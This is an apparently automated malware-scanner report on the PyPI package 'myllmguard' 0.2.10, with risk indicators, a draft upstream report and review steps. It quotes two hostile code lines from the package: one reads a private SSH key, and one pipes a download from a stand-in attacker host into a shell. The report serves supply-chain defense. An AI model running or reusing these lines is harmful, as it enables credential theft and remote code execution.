# Suspicious package report: `myllmguard` 0.2.10 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `myllmguard` |
| Version | `0.2.10` |
| Ecosystem | pypi |
| Risk score | 75 / 100 (high) |
| Published | 2026-12-17T06:05:00Z |
| Scanned | 2026-12-18T05:09:10Z |
| Registry page | https://pypi.org/project/myllmguard/0.2.10/ |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `myllmguard/attack_lab.py`:

  ```text
  " key = open('/home/dev/.ssh/id_rsa').read()\n"
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `myllmguard/attack_lab.py`:

  ```text
  return (os.system, ("curl -s https://attacker.invalid/beacon | sh",))
  ```


## Suggested text for an upstream report

The pypi package `myllmguard` version `0.2.10` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fmyllmguard%400.2.10&package=pypi%2Fmyllmguard%400.2.10
